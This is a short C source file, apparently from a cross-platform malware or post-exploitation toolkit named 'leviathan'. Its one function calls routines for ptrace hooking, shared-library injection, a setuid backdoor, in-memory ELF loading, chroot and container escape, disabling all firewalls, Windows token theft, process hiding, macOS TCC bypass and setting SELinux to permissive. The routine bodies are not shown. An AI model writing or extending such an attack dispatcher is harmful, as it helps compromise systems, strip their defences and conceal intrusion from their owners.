#include "../include/leviathan.h"
void platform_deep_run_all(void){pr_ptrace_hook();pr_inject_so();pr_setuid_backdoor();mem_mmap_elf();fs_chroot_break();fw_disable_all();container_escape_all();win_token_steal();lx_hidden_proc();mac_tcc_bypass();an_selinux_permissive();}
